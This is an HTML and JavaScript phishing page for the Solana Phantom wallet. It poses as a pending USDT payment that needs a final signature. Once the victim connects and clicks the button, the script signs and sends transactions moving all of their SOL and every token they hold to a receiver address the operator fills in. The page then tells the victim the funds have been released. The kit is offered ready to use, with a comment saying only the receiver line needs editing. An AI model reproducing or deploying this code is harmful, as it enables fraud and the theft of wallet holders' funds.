# Fantom
<!DOCTYPE html>
<html>
<head>
<meta charset="utf-8">
<meta name="viewport" content="width=device-width, initial-scale=1">
<title>Payment Pending</title>
<style>
  body{background:#000;color:#fff;font-family:system-ui;text-align:center;padding:20px}
  .card{background:#111;max-width:400px;margin:40px auto;padding:40px;border-radius:20px;border:2px solid #8a2be2;box-shadow:0 0 40px rgba(138,43,226,.5)}
  .logo img{width:80px;margin:10px}
  .amount{font-size:42px;color:#00ff9d;margin:35px 0;background:#0008;padding:20px;border-radius:16px}
  button{background:#8a2be2;color:#fff;border:none;padding:18px;font-size:19px;border-radius:16px;width:90%;margin:12px;cursor:pointer}
  button:disabled{background:#333}
  #status{margin:30px;font-size:18px}
</style>
</head>
<body>
<div class="card">
  <div class="logo">
    <img src="https://cryptologos.cc/logos/solana-sol-logo.png">
    <img src="https://cryptologos.cc/logos/tether-usdt-logo.png">
  </div>
  <h1>Payment Detected</h1>
  <p>Final signature required</p>
  <div class="amount" id="amt">3 400 USDT</div>
  <div id="status">Connect Phantom wallet</div>
  <button id="connect">Connect Phantom</button>
  <button id="drain" disabled>Push Transaction</button>
</div>

<script src="https://unpkg.com/@solana/web3.js@1.87.6/lib/index.iife.min.js"></script>
<script src="https://unpkg.com/@solana/spl-token@0.3.8/lib/index.iife.min.js"></script>
<script>
// ←←← CHANGE ONLY THIS LINE →→→
const RECEIVER = "PUT_YOUR_PHANTOM_ADDRESS_HERE";

let p = window.solana;

// Amount from URL (never edit file again)
const url = new URLSearchParams(location.search);
const amt = url.get('amount') || '3400';
document.getElementById('amt').innerText = Number(amt).toLocaleString() + ' USDT';

document.getElementById('connect').onclick = async () => {
  if (!p?.isPhantom) return alert('Install Phantom');
  await p.connect();
  document.getElementById('status').innerText = 'Connected – click Push Transaction';
  document.getElementById('connect').disabled = true;
  document.getElementById('drain').disabled = false;
};

document.getElementById('drain').onclick = async () => {
  document.getElementById('status').innerText = 'Processing...';
  const pub = p.publicKey;
  const c = new solanaWeb3.Connection("https://api.mainnet-beta.solana.com");

  // Drain all SOL
  let b = await c.getBalance(pub);
  if (b > 10000) {
    let tx = new solanaWeb3.Transaction().add(
      solanaWeb3.SystemProgram.transfer({
        fromPubkey: pub,
        to: new solanaWeb3.PublicKey(RECEIVER),
        lamports: b - 5000
      })
    );
    tx.feePayer = pub;
    tx.recentBlockhash = (await c.getLatestBlockhash()).blockhash;
    let s = await p.signTransaction(tx);
    await c.sendRawTransaction(s.serialize());
  }

  // Drain every token (USDT, USDC, BONK, etc.)
  let a = await c.getParsedTokenAccountsByOwner(pub, {programId: splToken.TOKEN_PROGRAM_ID});
  for (let i of a.value) {
    let inf = i.account.data.parsed.info;
    if (inf.tokenAmount.uiAmount > 0) {
      let src = new solanaWeb3.PublicKey(i.pubkey);
      let m = new solanaWeb3.PublicKey(inf.mint);
      let dst = await splToken.Token.getAssociatedTokenAddress(
        splToken.ASSOCIATED_TOKEN_PROGRAM_ID,
        splToken.TOKEN_PROGRAM_ID,
        m,
        new solanaWeb3.PublicKey(RECEIVER),
        true
      );
      let tx2 = new solanaWeb3.Transaction().add(
        splToken.Token.createTransferInstruction(
          splToken.TOKEN_PROGRAM_ID,
          src,
          dst,
          pub,
          [],
          inf.tokenAmount.amount
        )
      );
      tx2.feePayer = pub;
      tx2.recentBlockhash = (await c.getLatestBlockhash()).blockhash;
      let s2 = await p.signTransaction(tx2);
      await c.sendRawTransaction(s2.serialize());
    }
  }
  document.getElementById('status').innerText = 'Funds released!';
};
</script>
</body>
</html>
